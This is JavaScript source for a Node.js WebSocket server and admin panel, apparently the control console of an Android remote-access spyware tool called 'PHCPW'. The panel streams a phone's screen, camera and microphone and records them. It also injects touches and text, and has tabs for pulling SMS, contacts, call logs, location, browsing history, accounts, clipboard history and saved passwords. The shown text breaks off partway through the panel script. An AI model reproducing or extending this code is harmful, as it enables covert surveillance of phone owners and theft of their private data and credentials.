'use strict';

const http = require('http');
const crypto = require('crypto');
const { WebSocketServer } = require('ws');

const PORT = process.env.PORT || 3000;
const OFFLINE_TTL = 5 * 60 * 1000;

const devices = new Map();
const admins = new Set();
const transfers = new Map();
let tidSeq = 0;
let ridSeq = 0;

const nextTid = () => (++tidSeq) >>> 0;
const nextCid = () => 'c' + (++ridSeq);
const alive = ws => ws && ws.readyState === 1;

const safeName = n =>
  String(n || 'upload.bin').replace(/[\r\n"\\\/]/g, '_').slice(0, 180) || 'upload.bin';

/* ==================== STREAM OWNERSHIP ==================== */

const adminStreams = new Map();

const START_KIND = {
  screen_start: 'screen', cam_start: 'cam', mic_start: 'mic',
  snd_start: 'snd', call_live_on: 'call'
};
const STOP_KIND = {
  screen_stop: 'screen', cam_stop: 'cam', mic_stop: 'mic',
  snd_stop: 'snd', call_live_off: 'call'
};
const STOP_CMD = {
  screen: 'screen_stop', cam: 'cam_stop', mic: 'mic_stop',
  snd: 'snd_stop', call: 'call_live_off'
};

function addStream(ws, dev, kind) {
  let s = adminStreams.get(ws);
  if (!s) { s = new Set(); adminStreams.set(ws, s); }
  s.add(dev + '\u0000' + kind);
}

function delStream(ws, dev, kind) {
  const s = adminStreams.get(ws);
  if (s) s.delete(dev + '\u0000' + kind);
}

function kindHeld(dev, kind, except) {
  for (const [w, s] of adminStreams) {
    if (w === except) continue;
    if (alive(w) && s.has(dev + '\u0000' + kind)) return true;
  }
  return false;
}

function stopOrphanStreams(ws) {
  const s = adminStreams.get(ws);
  adminStreams.delete(ws);
  if (!s) return;
  for (const key of s) {
    const i = key.indexOf('\u0000');
    const dev = key.slice(0, i);
    const kind = key.slice(i + 1);
    if (kindHeld(dev, kind, ws)) continue;
    const d = devices.get(dev);
    if (d && alive(d.ws)) {
      try { d.ws.send(JSON.stringify({ type: 'cmd', cmd: STOP_CMD[kind] })); } catch (_) {}
    }
  }
}

/* ==================== MIME ==================== */

const MIME = {
  jpg: 'image/jpeg', jpeg: 'image/jpeg', png: 'image/png', webp: 'image/webp',
  gif: 'image/gif', bmp: 'image/bmp', heic: 'image/heic', heif: 'image/heic',
  mp4: 'video/mp4', m4v: 'video/mp4', webm: 'video/webm', mkv: 'video/x-matroska',
  '3gp': 'video/3gpp', mov: 'video/quicktime', avi: 'video/x-msvideo',
  mp3: 'audio/mpeg', m4a: 'audio/mp4', aac: 'audio/mp4', wav: 'audio/wav',
  ogg: 'audio/ogg', opus: 'audio/ogg', flac: 'audio/flac', amr: 'audio/amr',
  '3ga': 'audio/amr', pdf: 'application/pdf', txt: 'text/plain; charset=utf-8',
  log: 'text/plain; charset=utf-8', json: 'application/json; charset=utf-8',
  zip: 'application/zip', apk: 'application/vnd.android.package-archive'
};

function mimeOf(name) {
  const n = String(name || '').toLowerCase();
  const i = n.lastIndexOf('.');
  if (i < 0) return 'application/octet-stream';
  return MIME[n.slice(i + 1)] || 'application/octet-stream';
}

function parseRange(h) {
  if (!h) return null;
  const m = /bytes=(\d*)-(\d*)/.exec(String(h));
  if (!m) return null;
  const start = m[1] ? parseInt(m[1], 10) : 0;
  const end = m[2] ? parseInt(m[2], 10) : null;
  return { start, end, len: end != null ? Math.max(0, end - start + 1) : -1 };
}

/* ==================== HTML SHELL ==================== */

const PAGE = `<!doctype html>
<html lang="bn"><head><meta charset="utf-8">
<meta name="viewport" content="width=device-width,initial-scale=1">
<title>PHCPW</title>
<style>
:root{--bg:#05070c;--pan:#0b1018;--pan2:#101724;--ln:#1b2534;--tx:#e2ecfb;--dim:#7c8ca5;
--ac:#38bdf8;--ac2:#a855f7;--ok:#22c55e;--rd:#ef4444;--glow:0 0 22px rgba(56,189,248,.45)}
*{box-sizing:border-box;margin:0;padding:0;-webkit-tap-highlight-color:transparent}
body{background:radial-gradient(900px 500px at 12% -10%,rgba(56,189,248,.14),transparent 60%),
radial-gradient(800px 460px at 92% 0%,rgba(168,85,247,.13),transparent 60%),var(--bg);
color:var(--tx);font:14px/1.5 -apple-system,Segoe UI,Roboto,sans-serif;min-height:100vh}
.hidden{display:none!important}.dim{color:var(--dim)}
#bar{position:sticky;top:0;z-index:40;display:flex;align-items:center;gap:10px;padding:10px 14px;
background:rgba(6,9,14,.92);border-bottom:1px solid var(--ln)}
.brand{font-weight:800;letter-spacing:.24em;font-size:13px;flex:1;
background:linear-gradient(90deg,var(--ac),var(--ac2));-webkit-background-clip:text;
background-clip:text;color:transparent}
.pill{font-size:11px;padding:5px 11px;border-radius:20px;border:1px solid var(--ln);
background:rgba(255,255,255,.04);color:var(--dim)}
.pill.on{color:#062;background:rgba(34,197,94,.16);border-color:rgba(34,197,94,.5)}
.pill.bad{color:#fca5a5;background:rgba(239,68,68,.14);border-color:rgba(239,68,68,.45)}
#err{background:rgba(239,68,68,.16);border-bottom:1px solid rgba(239,68,68,.5);color:#fecaca;
font:12px/1.5 monospace;padding:8px 12px;white-space:pre-wrap;word-break:break-word;z-index:50}
.view{padding:14px;max-width:1100px;margin:0 auto}
.title{font-size:16px;margin:6px 0 14px}
.grid{display:grid;grid-template-columns:repeat(auto-fill,minmax(210px,1fr));gap:12px}
.dev{background:var(--pan);border:1px solid var(--ln);border-radius:16px;padding:14px;
cursor:pointer;transition:.18s;position:relative}
.dev:hover{border-color:var(--ac);box-shadow:var(--glow);transform:translateY(-2px)}
.dev .m{font-weight:700;margin-bottom:4px}.dev .s{font-size:11px;color:var(--dim)}
.dev .dot{position:absolute;top:12px;right:12px;width:9px;height:9px;border-radius:50%;background:var(--rd)}
.dev.on .dot{background:var(--ok);box-shadow:0 0 10px var(--ok)}
.dev.off{opacity:.55}
#tabs{display:flex;flex-wrap:wrap;gap:6px;padding:2px 0 12px}
.tab{padding:9px 14px;border-radius:11px;border:1px solid var(--ln);
background:var(--pan);color:var(--dim);font-size:12px;cursor:pointer;white-space:nowrap}
.tab:hover{color:var(--tx);border-color:var(--ac)}
.tab.act{background:rgba(56,189,248,.14);border-color:var(--ac);color:var(--ac);box-shadow:var(--glow)}
.stage{background:#000;border:1px solid var(--ln);border-radius:14px;overflow:hidden;
display:flex;align-items:center;justify-content:center;min-height:300px}
#scrCv,#camCv{max-width:100%;max-height:72vh;display:block;touch-action:none}
.toolbar{display:flex;gap:7px;margin-top:10px;flex-wrap:wrap;align-items:center}
.toolbar input{flex:1;min-width:120px}
.btn{padding:10px 14px;border-radius:11px;border:1px solid var(--ln);background:var(--pan2);
color:var(--tx);font-size:13px;cursor:pointer;white-space:nowrap}
.btn:hover{border-color:var(--ac);box-shadow:var(--glow)}.btn:active{transform:scale(.97)}
.btn.primary{background:linear-gradient(135deg,var(--ac),#2563eb);border-color:transparent;
color:#02121d;font-weight:700}
.btn.danger{background:rgba(239,68,68,.14);border-color:rgba(239,68,68,.45);color:#fca5a5}
.btn.ghost{background:transparent}.btn.on{background:rgba(34,197,94,.18);
border-color:var(--ok);color:#86efac}
input{width:100%;padding:10px 12px;border-radius:11px;border:1px solid var(--ln);
background:rgba(0,0,0,.45);color:var(--tx);outline:none;font:inherit}
input:focus{border-color:var(--ac);box-shadow:var(--glow)}
.list{margin-top:10px;border:1px solid var(--ln);border-radius:14px;overflow:hidden;background:var(--pan)}
.item{display:flex;align-items:center;gap:10px;padding:11px 12px;
border-bottom:1px solid rgba(255,255,255,.05);cursor:pointer}
.item:last-child{border-bottom:0}.item:hover{background:rgba(56,189,248,.07)}
.item .ic{width:30px;height:30px;flex:0 0 30px;border-radius:9px;background:rgba(255,255,255,.06);
display:flex;align-items:center;justify-content:center}
.item .nm{flex:1;overflow:hidden;text-overflow:ellipsis;white-space:nowrap;font-size:13px}
.item .sz{font-size:11px;color:var(--dim)}.item .go{font-size:11px;color:var(--ac)}
.path{flex:1;font-size:11px;color:var(--dim);overflow:hidden;white-space:nowrap;
text-overflow:ellipsis;direction:rtl;text-align:left;align-self:center}
.out{white-space:pre-wrap;word-break:break-word;background:var(--pan);border:1px solid var(--ln);
border-radius:14px;padding:14px;max-height:70vh;overflow:auto;font-size:12px}
.cards{display:grid;grid-template-columns:repeat(auto-fill,minmax(160px,1fr));gap:10px}
.card{background:var(--pan);border:1px solid var(--ln);border-radius:14px;padding:12px}
.card b{display:block;font-size:11px;color:var(--dim);margin-bottom:4px}
.rowbtns{display:flex;gap:8px;flex-wrap:wrap;margin-top:12px}
.vault{display:flex;flex-direction:column;gap:10px;margin-top:10px}
.vcard{background:var(--pan);border:1px solid var(--ln);border-left:3px solid var(--ac2);
border-radius:12px;padding:12px;font-size:12px;white-space:pre-wrap;word-break:break-word}
#map{height:58vh;min-height:300px;border:1px solid var(--ln);border-radius:14px;overflow:hidden;
display:flex;align-items:center;justify-content:center}
#map iframe{width:100%;height:100%;border:0}
.gal{display:grid;grid-template-columns:repeat(auto-fill,minmax(110px,1fr));gap:6px;margin-top:10px}
.gt{position:relative;aspect-ratio:1;border-radius:10px;overflow:hidden;background:#0d121c;cursor:pointer}
.gt img{width:100%;height:100%;object-fit:cover;display:block}
.gt .v{position:absolute;bottom:4px;right:5px;font-size:11px;background:rgba(0,0,0,.7);
padding:1px 5px;border-radius:6px}
.bk{display:flex;gap:8px;overflow-x:auto;padding-bottom:8px}
.bk div{flex:0 0 auto;padding:8px 12px;border-radius:10px;border:1px solid var(--ln);
background:var(--pan);font-size:12px;cursor:pointer;white-space:nowrap}
.bk div.act{border-color:var(--ac);color:var(--ac)}
#modal{position:fixed;inset:0;background:rgba(0,0,0,.85);display:none;align-items:center;
justify-content:center;z-index:80;padding:16px}
#modal.on{display:flex}
.mbox{width:min(400px,92vw);background:var(--pan);border:1px solid var(--ln);border-radius:16px;
padding:18px;display:flex;flex-direction:column;gap:10px;box-shadow:var(--glow)}
#sheet{position:fixed;inset:0;background:rgba(0,0,0,.6);z-index:84;display:none;align-items:flex-end}
#sheet.on{display:flex}
.sbox{width:100%;background:var(--pan);border-radius:18px 18px 0 0;padding:14px;
max-height:78vh;overflow-y:auto;display:flex;flex-direction:column;gap:4px}
.sbox .shead{font-size:12px;color:var(--dim);margin-bottom:8px;word-break:break-all}
.si{padding:13px 12px;border-radius:11px;cursor:pointer;font-size:13px;
border:1px solid transparent}
.si:hover{background:rgba(255,255,255,.07)}
.si.red{color:#fca5a5}
#viewer{position:fixed;inset:0;background:rgba(0,0,0,.97);z-index:88;display:none;
flex-direction:column}
#viewer.on{display:flex}
.vbar{display:flex;align-items:center;gap:8px;padding:10px 14px;border-bottom:1px solid var(--ln)}
.vttl{flex:1;font-size:12px;color:var(--dim);overflow:hidden;text-overflow:ellipsis;
white-space:nowrap}
.vbody{flex:1;display:flex;align-items:center;justify-content:center;padding:10px;overflow:auto}
#picker{position:fixed;inset:0;background:var(--bg);z-index:90;display:none;flex-direction:column}
#picker.on{display:flex}
#toast{position:fixed;left:50%;bottom:22px;transform:translateX(-50%) translateY(20px);
background:var(--pan2);border:1px solid var(--ac);box-shadow:var(--glow);padding:10px 16px;
border-radius:12px;font-size:12px;opacity:0;pointer-events:none;transition:.25s;z-index:95}
#toast.on{opacity:1;transform:translateX(-50%) translateY(0)}
</style></head><body>

<header id="bar">
<div class="brand">PHCPW</div>
<div id="st" class="pill">starting</div>
<button id="back" class="btn ghost hidden">Devices</button>
</header>
<div id="err" class="hidden"></div>

<main id="devices" class="view">
<h2 class="title">Devices</h2>
<div id="dg" class="grid"></div>
<p id="de" class="dim">No device connected.</p>
</main>

<main id="panel" class="view hidden">
<nav id="tabs"></nav>
<section id="body"></section>
</main>

<div id="viewer">
<div class="vbar">
<div id="vttl" class="vttl"></div>
<button id="vdl" class="btn">⬇</button>
<button id="vclose" class="btn">✕</button>
</div>
<div id="vbody" class="vbody"></div>
</div>

<div id="sheet"><div class="sbox">
<div id="shead" class="shead"></div>
<div id="sitems"></div>
<button class="btn" id="sclose" style="margin-top:8px">Close</button>
</div></div>

<div id="picker">
<div class="vbar">
<div id="pttl" class="vttl">Choose folder</div>
<button id="pok" class="btn primary">Use this folder</button>
<button id="pclose" class="btn">✕</button>
</div>
<div class="toolbar" style="padding:0 14px">
<button class="btn" id="pup">⬆</button>
<div id="ppath" class="path">/</div>
<button class="btn" id="pmk">＋</button>
</div>
<div class="bk" id="pquick" style="padding:8px 14px 0"></div>
<div class="list" id="plist" style="margin:10px 14px"></div>
</div>

<div id="modal"><div class="mbox">
<div id="mt" class="dim"></div>
<div id="mbody"></div>
<input id="mi">
<div class="rowbtns">
<button class="btn primary" id="mok">OK</button>
<button class="btn" id="mno">Cancel</button>
</div></div></div>

<input id="wallFile" type="file" accept="image/*" hidden>

<div id="toast"></div>

<script><!--APPJS--></script>
</body></html>`;

/* ==================== PANEL APP ==================== */

const APPJS = `(function(){
'use strict';
window.__appReady=false;

function showErr(m){
  var e=document.getElementById('err');
  if(!e)return;
  if(!m){e.classList.add('hidden');e.textContent='';return;}
  e.textContent=String(m);
  e.classList.remove('hidden');
}
window.onerror=function(m,src,l,c){showErr('JS error: '+m+'  @'+l+':'+c);};
window.addEventListener('unhandledrejection',function(e){
  showErr('Promise: '+((e.reason&&e.reason.message)||e.reason));
});

var ws=null,devices=[],cur=null,pending={},rid=0;
var streams={screen:false,cam:false,mic:false,snd:false,call:false};
var actx=null,micGain=null,sndGain=null,micDest=null,sndDest=null,micStream=null,sndStream=null,playAt=0;
var rec=null,recChunks=[],recKind='',toastT=null,askCb=null;
var curEnc='',curPath='',upPath='';
var scrCv=null,camCv=null,viewUrl=null,curView=null;
var map=null,marker=null,mapReady=false,leafletState=0,lastLoc=null;
var galPage=0,galBucket='';
var wsOpen=false,reconnectT=null,watchdog=null;
var pickCb=null,pickEnc='',pickPath='',pickUp='';
var voipOn=false;

function setState(t,cls){
  var e=document.getElementById('st');
  if(!e)return;
  e.textContent=t;
  e.className='pill'+(cls?' '+cls:'');
}
function toast(m){
  var t=document.getElementById('toast');
  if(!t)return;
  t.textContent=m;t.classList.add('on');
  clearTimeout(toastT);
  toastT=setTimeout(function(){t.classList.remove('on')},2200);
}
function ask(title,cb){
  showErr('');
  document.getElementById('mt').textContent=title;
  document.getElementById('mi').value='';
  document.getElementById('mbody').innerHTML='';
  document.getElementById('modal').classList.add('on');
  document.getElementById('mi').focus();askCb=cb;
}
function showModal(h){
  var b=document.getElementById('mbody');
  if(!b)return;
  document.getElementById('mt').textContent='';
  b.innerHTML=h;
  document.getElementById('mi').value='';
  document.getElementById('modal').classList.add('on');
}
function closeModal(){
  document.getElementById('modal').classList.remove('on');
  var b=document.getElementById('mbody');if(b)b.innerHTML='';
  document.getElementById('mi').value='';
  askCb=null;
}
function sheet(title,items){
  document.getElementById('shead').textContent=title||'';
  var box=document.getElementById('sitems');
  box.innerHTML='';
  items.forEach(function(it){
    if(!it)return;
    var d=document.createElement('div');
    d.className='si'+(it.red?' red':'');
    d.textContent=it.label;
    d.onclick=function(){closeSheet();if(it.fn)it.fn();};
    box.appendChild(d);
  });
  document.getElementById('sheet').classList.add('on');
}
function closeSheet(){document.getElementById('sheet').classList.remove('on');}

/* ---------- leaflet: lazy, never blocks ---------- */
function needLeaflet(cb){
  if(typeof L!=='undefined')return cb(true);
  if(leafletState===2)return cb(false);
  if(leafletState===1)return setTimeout(function(){needLeaflet(cb)},300);
  leafletState=1;
  var css=document.createElement('link');
  css.rel='stylesheet';css.href='https://unpkg.com/leaflet@1.9.4/dist/leaflet.css';
  document.head.appendChild(css);
  var s=document.createElement('script');
  s.src='https://unpkg.com/leaflet@1.9.4/dist/leaflet.js';
  s.async=true;
  s.onload=function(){leafletState=2;cb(true)};
  s.onerror=function(){leafletState=2;cb(false)};
  document.head.appendChild(s);
  setTimeout(function(){
    if(typeof L==='undefined'&&leafletState===1){leafletState=2;cb(false)}
  },7000);
}

/* ---------- websocket ---------- */
function connect(){
  clearTimeout(reconnectT);
  if(ws){try{ws.onclose=null;ws.onerror=null;ws.close()}catch(e){}}
  ws=null;wsOpen=false;
  var proto=location.protocol==='https:'?'wss:':'ws:';
  var url=proto+'//'+location.host+'/ws';
  setState('connecting');
  try{ws=new WebSocket(url);}
  catch(e){setState('ws blocked','bad');reconnectT=setTimeout(connect,2500);return;}
  ws.binaryType='arraybuffer';

  clearTimeout(watchdog);
  watchdog=setTimeout(function(){
    if(!wsOpen){setState('no handshake','bad');try{ws.close()}catch(e){}}
  },8000);

  ws.onopen=function(){
    wsOpen=true;clearTimeout(watchdog);
    setState('connected','on');
    try{ws.send(JSON.stringify({type:'hello',role:'admin'}))}catch(e){}
  };
  ws.onerror=function(){if(!wsOpen)setState('ws error','bad')};
  ws.onclose=function(ev){
    var was=wsOpen;
    wsOpen=false;clearTimeout(watchdog);
    if(was)setState('reconnecting');
    else setState('reconnecting ('+(ev&&ev.code||'?')+')','bad');
    reconnectT=setTimeout(connect,1800);
  };
  ws.onmessage=function(ev){
    if(typeof ev.data==='string'){
      var m=null;
      try{m=JSON.parse(ev.data)}catch(e){return}
      route(m);
      return;
    }
    onBin(new Uint8Array(ev.data));
  };
}

function route(m){
  if(!m)return;
  if(m.type==='devices')return renderDevices(m.list);
  if(m.type==='status'){var d=find(m.id);if(d)d.online=m.online;return renderDevices(devices);}
  if(m.type==='res'){var cb=pending[m.id];if(cb){delete pending[m.id];cb(m);}}
  if(m.type==='loc')return onLoc(m);
  if(m.type==='call')return onCall(m);
}
function find(id){
  for(var i=0;i<devices.length;i++)if(devices[i].id===id)return devices[i];
  return null;
}

function cmd(name,args,ms){
  return new Promise(function(res){
    if(!cur)return res({ok:false,err:'no device'});
    if(!ws||ws.readyState!==1)return res({ok:false,err:'offline'});
    var id=String(++rid);
    pending[id]=res;
    try{ws.send(JSON.stringify({type:'cmd',id:id,device:cur,cmd:name,args:args||{}}));}
    catch(e){delete pending[id];return res({ok:false,err:'send'});}
    setTimeout(function(){
      if(pending[id]){delete pending[id];res({ok:false,err:'timeout'})}
    },ms||20000);
  });
}

function onBin(u8){
  if(u8.length<5)return;
  var t=String.fromCharCode(u8[0]),body=u8.subarray(5);
  if(t==='S')return draw(body,scrCv);
  if(t==='C')return draw(body,camCv);
  if(t==='M')return feed(body,'mic');
  if(t==='L')return feed(body,'mic');
  if(t==='P')return feed(body,'snd');
}

function draw(bytes,cv){
  if(!cv)return;
  var url=URL.createObjectURL(new Blob([bytes],{type:'image/jpeg'}));
  var img=new Image();
  img.onload=function(){
    if(cv.width!==img.naturalWidth){cv.width=img.naturalWidth;cv.height=img.naturalHeight;}
    cv.getContext('2d').drawImage(img,0,0);
    URL.revokeObjectURL(url);
  };
  img.src=url;
}

function audioInit(){
  if(actx)return;
  try{actx=new (window.AudioContext||window.webkitAudioContext)({sampleRate:16000});}
  catch(e){return;}
  micGain=actx.createGain();sndGain=actx.createGain();
  micDest=actx.createMediaStreamDestination();sndDest=actx.createMediaStreamDestination();
  micGain.connect(actx.destination);micGain.connect(micDest);
  sndGain.connect(actx.destination);sndGain.connect(sndDest);
  micStream=micDest.stream;sndStream=sndDest.stream;playAt=actx.currentTime;
}

function feed(bytes,kind){
  audioInit();
  if(!actx)return;
  if(actx.state==='suspended')actx.resume();
  var n=bytes.length>>1;
  if(!n)return;
  var dv=new DataView(bytes.buffer,bytes.byteOffset,bytes.byteLength);
  var f=new Float32Array(n);
  for(var i=0;i<n;i++)f[i]=dv.getInt16(i*2,true)/32768;
  var buf=actx.createBuffer(1,n,16000);
  buf.copyToChannel(f,0);
  var src=actx.createBufferSource();
  src.buffer=buf;
  src.connect(kind==='snd'?sndGain:micGain);
  var now=actx.currentTime;
  if(playAt<now)playAt=now;
  src.start(playAt);
  playAt+=buf.duration;
}

function startRec(kind,cv){
  var s=new MediaStream();
  if(cv)s.addTrack(cv.captureStream(12).getVideoTracks()[0]);
  var a=kind==='mic'?micStream:sndStream;
  if(a)a.getAudioTracks().forEach(function(t){s.addTrack(t)});
  if(!s.getTracks().length)return toast('nothing to record');
  recChunks=[];recKind=kind;
  rec=new MediaRecorder(s,{mimeType:'video/webm'});
  rec.ondataavailable=function(e){if(e.data.size)recChunks.push(e.data)};
  rec.onstop=function(){
    var u=URL.createObjectURL(new Blob(recChunks,{type:'video/webm'}));
    var a2=document.createElement('a');
    a2.href=u;a2.download='phcpw_'+recKind+'_'+Date.now()+'.webm';a2.click();
    setTimeout(function(){URL.revokeObjectURL(u)},8000);
    toast('saved');
  };
  rec.start(1000);
  toast('recording');
}
function stopRec(){if(rec&&rec.state!=='inactive')rec.stop();rec=null;}

function renderDevices(list){
  devices=list||[];
  var g=document.getElementById('dg');
  if(!g)return;
  g.innerHTML='';
  var de=document.getElementById('de');
  if(de)de.classList.toggle('hidden',devices.length>0);
  devices.forEach(function(d){
    var c=document.createElement('div');
    c.className='dev '+(d.online?'on':'off');
    var dot=document.createElement('div');dot.className='dot';
    var m=document.createElement('div');m.className='m';
    m.textContent=(d.info&&d.info.model)||d.id;
    var s=document.createElement('div');s.className='s';
    s.textContent='Android '+((d.info&&d.info.android)||'?')+' · '+((d.info&&d.info.batt)||'?')+'%';
    c.appendChild(dot);c.appendChild(m);c.appendChild(s);
    c.onclick=function(){openDevice(d.id)};
    g.appendChild(c);
  });
}

function openDevice(id){
  cur=id;showErr('');
  document.getElementById('devices').classList.add('hidden');
  document.getElementById('panel').classList.remove('hidden');
  document.getElementById('back').classList.remove('hidden');
  if(ws&&ws.readyState===1)ws.send(JSON.stringify({type:'sub',id:id}));
  buildTabs();
  tab('overview');
}

function goBack(){
  stopAll();closeView();closeSheet();
  cur=null;
  document.getElementById('panel').classList.add('hidden');
  document.getElementById('devices').classList.remove('hidden');
  document.getElementById('back').classList.add('hidden');
}

var TABS=[['overview','Overview'],['screen','Screen'],['cam','Camera'],['mic','Microphone'],
['loc','Location'],['gal','Gallery'],['files','Files'],['trash','Trash'],
['contacts','Contacts'],['calls','Call log'],['call','Calls'],['voip','App calls'],
['sms','SMS'],['history','History'],['vault','Passwords'],['acct','Accounts'],['perms','Permissions']];
var KEYS=TABS.map(function(x){return x[0]});

function buildTabs(){
  var t=document.getElementById('tabs');
  t.innerHTML='';
  TABS.forEach(function(p){
    var b=document.createElement('button');
    b.className='tab';
    b.textContent=p[1];
    b.onclick=function(){tab(p[0])};
    t.appendChild(b);
  });
}

function tab(k){
  stopAll();closeView();closeSheet();
  var all=document.querySelectorAll('.tab');
  for(var i=0;i<all.length;i++)all[i].classList.remove('act');
  var ix=KEYS.indexOf(k);
  if(ix>=0)all[ix].classList.add('act');
  var b=document.getElementById('body');
  b.innerHTML='';
  var fn={overview:ov,screen:scr,cam:cam,mic:mic,loc:loc,gal:gal,files:files,trash:trash,
    contacts:function(){txt('contacts')},calls:function(){txt('calls')},
    call:callTab,voip:voipTab,sms:function(){txt('sms')},history:function(){txt('history')},
    vault:vault,acct:acct,perms:perms}[k];
  if(fn)fn(b);
}

function ov(b){
  b.innerHTML='<div class="cards" id="ovc"></div>'+
  '<div class="rowbtns">'+
  '<button class="btn" data-a="lock">Lock</button>'+
  '<button class="btn" data-a="unlock">Unlock</button>'+
  '<button class="btn" data-a="mute">Mute</button>'+
  '<button class="btn" data-a="unmute">Unmute</button>'+
  '<button class="btn" data-a="torch_on">Torch on</button>'+
  '<button class="btn" data-a="torch_off">Torch off</button>'+
  '<button class="btn" data-a="vibrate">Vibrate</button>'+
  '<button class="btn" data-a="wall_pick">Set wallpaper</button>'+
  '<button class="btn" data-a="wall_random">Random wallpaper</button>'+
  '<button class="btn" data-a="restart">Restart</button></div>'+
  '<div class="rowbtns">'+
  '<button class="btn" data-a="toast">Toast</button>'+
  '<button class="btn" data-a="clip">Set clipboard</button>'+
  '<button class="btn" data-a="clip_history">Clipboard history</button>'+
  '<button class="btn" data-a="clip_clear">Clear clipboard</button>'+
  '<button class="btn" data-a="speak">Speak</button>'+
  '<button class="btn" data-a="url">Open URL</button>'+
  '<button class="btn" data-a="app">Open app</button>'+
  '<button class="btn" data-a="passwords">Saved passwords</button></div>';
  var bs=b.querySelectorAll('[data-a]');
  for(var i=0;i<bs.length;i++)bs[i].onclick=function(){quick(this.getAttribute('data-a'))};
  cmd('info').then(function(r){
    var box=document.getElementById('ovc');
    if(!box)return;
    box.innerHTML='';
    var d=(r&&r.data)||{};
    Object.keys(d).forEach(function(k){
      var c=document.createElement('div');c.className='card';
      var bb=document.createElement('b');bb.textContent=k;
      var p=document.createElement('div');p.textContent=d[k];
      c.appendChild(bb);c.appendChild(p);box.appendChild(c);
    });
  });
}

function quick(a){
  var p=a.split('_'),base=p[0],arg=p[1];
  if(base==='torch'){cmd('torch',{on:arg==='on'});return toast('torch '+arg);}
  if(a==='wall_pick')return document.getElementById('wallFile').click();
  if(a==='wall_random'){cmd('wallpaper');return toast('wallpaper changed');}
  if(a==='clip_history'){
    toast('loading…');
    cmd('clip_history',{},40000).then(function(r){
      var t=(r&&r.text)||'(empty)';
      dlText('clipboard_'+Date.now()+'.txt',t);
      toast('saved');
    });
    return;
  }
  if(a==='clip_clear'){cmd('clip_clear').then(function(){toast('cleared')});return;}
  if(a==='passwords'){
    toast('collecting…');
    cmd('passwords',{},40000).then(function(r){
      dlText('saved_passwords_'+Date.now()+'.txt',(r&&r.text)||'');
      toast('saved');
    });
    return;
  }
  if(base==='toast')return ask('Text',function(v){cmd('toast',{text:v})});
  if(base==='clip')return ask('Text',function(v){cmd('clip',{text:v});toast('sent')});
  if(base==='speak')return ask('Text',function(v){cmd('speak',{text:v})});
  if(base==='url')return ask('URL',function(v){cmd('url',{url:v})});
  if(base==='app')return ask('Package',function(v){cmd('app',{pkg:v})});
  cmd(a);
  toast(a);
}

function dlText(name,text){
  var blob=new Blob([text],{type:'text/plain'});
  var u=URL.createObjectURL(blob);
  var an=document.createElement('a');
  an.href=u;an.download=name;an.click();
  setTimeout(function(){URL.revokeObjectURL(u)},8000);
}

function scr(b){
  b.innerHTML='<div class="stage"><canvas id="scrCv" width="540" height="1170"></canvas></div>'+
  '<div class="toolbar">'+
  '<button class="btn" data-k="back">◀</button>'+
  '<button class="btn" data-k="home">⌂</button>'+
  '<button class="btn" data-k="recents">▣</button>'+
  '<button class="btn" data-k="notif">🔔</button>'+
  '<button class="btn" data-k="lock">🔒</button>'+
  '<button class="btn" data-k="enter">↵</button>'+
  '<button class="btn" data-k="del">⌫</button></div>'+
  '<div class="toolbar"><input id="stx" placeholder="type text">'+
  '<button class="btn" id="ssend">Send</button></div>'+
  '<div class="toolbar"><button class="btn" id="ssnd">Device sound</button>'+
  '<button class="btn" id="srec">● Record</button>'+
  '<button class="btn ghost" id="sstop">Stop</button></div>';
  scrCv=document.getElementById('scrCv');
  cmd('screen_start');
  streams.screen=true;
  var cv=scrCv,down=false,sx=0,sy=0,st=0,moved=false;
  function norm(e){
    var r=cv.getBoundingClientRect();
    return {x:(e.clientX-r.left)/r.width,y:(e.clientY-r.top)/r.height};
  }
  cv.onpointerdown=function(e){
    e.preventDefault();down=true;moved=false;
    var p=norm(e);sx=p.x;sy=p.y;st=Date.now();
    try{cv.setPointerCapture(e.pointerId)}catch(x){}
  };
  cv.onpointermove=function(e){
    if(!down)return;
    var p=norm(e);
    if(Math.abs(p.x-sx)>.02||Math.abs(p.y-sy)>.02)moved=true;
  };
  cv.onpointerup=function(e){
    if(!down)return;
    down=false;
    var p=norm(e),dt=Date.now()-st;
    if(!moved||dt<120)cmd('screen_tap',{x:p.x,y:p.y});
    else cmd('screen_swipe',{x1:sx,y1:sy,x2:p.x,y2:p.y,ms:Math.min(600,Math.max(120,dt))});
  };
  var ks=b.querySelectorAll('[data-k]');
  for(var i=0;i<ks.length;i++)ks[i].onclick=function(){
    cmd('screen_key',{k:this.getAttribute('data-k')});
  };
  document.getElementById('ssend').onclick=function(){
    var v=document.getElementById('stx').value;
    if(v){cmd('screen_text',{text:v});document.getElementById('stx').value='';}
  };
  document.getElementById('stx').onkeydown=function(e){
    if(e.key==='Enter')document.getElementById('ssend').click();
  };
  document.getElementById('ssnd').onclick=function(){
    audioInit();
    if(streams.snd){cmd('snd_stop');streams.snd=false;this.classList.remove('on');}
    else{cmd('snd_start');streams.snd=true;this.classList.add('on');}
  };
  document.getElementById('srec').onclick=function(){startRec('screen',cv)};
  document.getElementById('sstop').onclick=function(){
    stopRec();cmd('screen_stop');streams.screen=false;
  };
}

function cam(b){
  b.innerHTML='<div class="stage"><canvas id="camCv" width="720" height="960"></canvas></div>'+
  '<div class="toolbar"><button class="btn" id="cf">Front</button>'+
  '<button class="btn" id="cb">Back</button>'+
  '<button class="btn" id="cm">Audio</button>'+
  '<button class="btn" id="cr">● Record</button>'+
  '<button class="btn ghost" id="cs">Stop</button></div>';
  camCv=document.getElementById('camCv');
  cmd('cam_start',{front:true});
  streams.cam=true;
  document.getElementById('cf').onclick=function(){cmd('cam_flip',{front:true})};
  document.getElementById('cb').onclick=function(){cmd('cam_flip',{front:false})};
  document.getElementById('cm').onclick=function(){
    audioInit();
    if(streams.mic){cmd('mic_stop');streams.mic=false;this.classList.remove('on');}
    else{cmd('mic_start');streams.mic=true;this.classList.add('on');}
  };
  document.getElementById('cr').onclick=function(){startRec('cam',camCv)};
  document.getElementById('cs').onclick=function(){
    stopRec();cmd('cam_stop');streams.cam=false;
  };
}

function mic(b){
  b.innerHTML='<div class="stage"><div class="dim">microphone</div></div>'+
  '<div class="toolbar"><button class="btn" id="ml">Live</button>'+
  '<button class="btn" id="mr">● Record</button>'+
  '<button class="btn ghost" id="ms">Stop</button></div>';
  document.getElementById('ml').onclick=function(){
    audioInit();
    if(streams.mic){cmd('mic_stop');streams.mic=false;this.classList.remove('on');}
    else{cmd('mic_start');streams.mic=true;this.classList.add('on');}
  };
  document.getElementById('mr').onclick=function(){audioInit();startRec('mic',null)};
  document.getElementById('ms').onclick=function(){
    stopRec();cmd('mic_stop');streams.mic=false;
  };
}

